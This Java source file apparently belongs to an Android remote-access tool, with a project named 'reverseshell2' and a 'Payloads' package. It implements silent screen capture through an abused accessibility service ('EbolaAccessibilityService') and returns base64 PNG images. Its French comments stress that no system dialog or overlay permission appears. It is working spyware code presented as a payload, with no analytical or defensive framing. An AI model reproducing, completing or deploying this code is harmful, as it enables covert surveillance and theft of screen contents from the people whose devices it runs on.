package com.example.reverseshell2.Payloads;

import android.accessibilityservice.AccessibilityService;
import android.content.Context;
import android.graphics.Bitmap;
import android.hardware.HardwareBuffer;
import android.os.Handler;
import android.os.Looper;
import android.util.Base64;
import android.util.Log;
import android.view.Display;

import com.example.reverseshell2.EbolaAccessibilityService;

import java.io.ByteArrayOutputStream;
import java.util.concurrent.Executor;

/**
 * Capture d'ecran silencieuse via AccessibilityService.takeScreenshot (API 30+).
 * Utilisee uniquement si le service d'accessibilite EbolaAccessibilityService
 * est actif ; aucun dialogue systeme, aucune permission d'overlay.
 * Retourne un PNG base64 ou null (echec / service inactif).
 */
public final class AccessibilityScreenshot {
    private static final String TAG = "AccessibilityShot";

    private AccessibilityScreenshot() {
    }

    public static String capture(Context context, long timeoutMs) {
        if (context == null) {
            return null;
        }
        final AccessibilityService service = EbolaAccessibilityService.getInstance();
        if (service == null) {
            return null;
        }
        final Object lock = new Object();
        final Bitmap[] holder = new Bitmap[1];
        final int[] failure = new int[1];
        final Handler main = new Handler(Looper.getMainLooper());
        final Executor executor = new Executor() {
            @Override
            public void execute(Runnable command) {
                main.post(command);
            }
        };

        try {
            main.post(new Runnable() {
                @Override
                public void run() {
                    try {
                        service.takeScreenshot(Display.DEFAULT_DISPLAY, executor,
                                new AccessibilityService.TakeScreenshotCallback() {
                                    @Override
                                    public void onSuccess(AccessibilityService.ScreenshotResult result) {
                                        Bitmap soft = null;
                                        HardwareBuffer buffer = null;
                                        Bitmap wrapped = null;
                                        boolean ok = false;
                                        try {
                                            buffer = result.getHardwareBuffer();
                                            wrapped = Bitmap.wrapHardwareBuffer(
                                                    buffer, result.getColorSpace());
                                            if (wrapped != null) {
                                                soft = wrapped.copy(Bitmap.Config.ARGB_8888, false);
                                            }
                                            ok = soft != null;
                                        } catch (Throwable t) {
                                            Log.w(TAG, "conversion capture: " + t);
                                        } finally {
                                            if (wrapped != null) {
                                                try {
                                                    wrapped.recycle();
                                                } catch (Throwable ignored) {
                                                }
                                            }
                                            if (buffer != null) {
                                                try {
                                                    buffer.close();
                                                } catch (Throwable ignored) {
                                                }
                                            }
                                            synchronized (lock) {
                                                if (ok) {
                                                    holder[0] = soft;
                                                } else {
                                                    failure[0] = AccessibilityService
                                                            .ERROR_TAKE_SCREENSHOT_INTERNAL_ERROR;
                                                }
                                                lock.notifyAll();
                                            }
                                        }
                                    }

                                    @Override
                                    public void onFailure(int errorCode) {
                                        synchronized (lock) {
                                            failure[0] = errorCode == 0
                                                    ? AccessibilityService.ERROR_TAKE_SCREENSHOT_INTERNAL_ERROR
                                                    : errorCode;
                                            lock.notifyAll();
                                        }
                                    }
                                });
                    } catch (Throwable t) {
                        Log.w(TAG, "takeScreenshot: " + t);
                        synchronized (lock) {
                            failure[0] = AccessibilityService.ERROR_TAKE_SCREENSHOT_INTERNAL_ERROR;
                            lock.notifyAll();
                        }
                    }
                }
            });

            Bitmap bmp;
            synchronized (lock) {
                long deadline = System.currentTimeMillis() + Math.max(1000L, timeoutMs);
                while (holder[0] == null && failure[0] == 0) {
                    long remain = deadline - System.currentTimeMillis();
                    if (remain <= 0) {
                        break;
                    }
                    try {
                        lock.wait(remain);
                    } catch (InterruptedException ie) {
                        Thread.currentThread().interrupt();
                        break;
                    }
                }
                bmp = holder[0];
            }
            if (bmp == null) {
                if (failure[0] != 0) {
                    Log.w(TAG, "takeScreenshot echec code=" + failure[0]);
                } else {
                    Log.w(TAG, "takeScreenshot delai expire");
                }
                return null;
            }
            try {
                ByteArrayOutputStream bos = new ByteArrayOutputStream();
                if (!bmp.compress(Bitmap.CompressFormat.PNG, 100, bos)) {
                    return null;
                }
                byte[] png = bos.toByteArray();
                if (png.length <= 8
                        || (png[0] & 0xFF) != 0x89
                        || png[1] != 0x50
                        || png[2] != 0x4E
                        || png[3] != 0x47) {
                    return null;
                }
                return Base64.encodeToString(png, Base64.NO_WRAP);
            } finally {
                try {
                    bmp.recycle();
                } catch (Throwable ignored) {
                }
            }
        } catch (Throwable t) {
            Log.w(TAG, "capture accessibilite: " + t);
            return null;
        }
    }
}
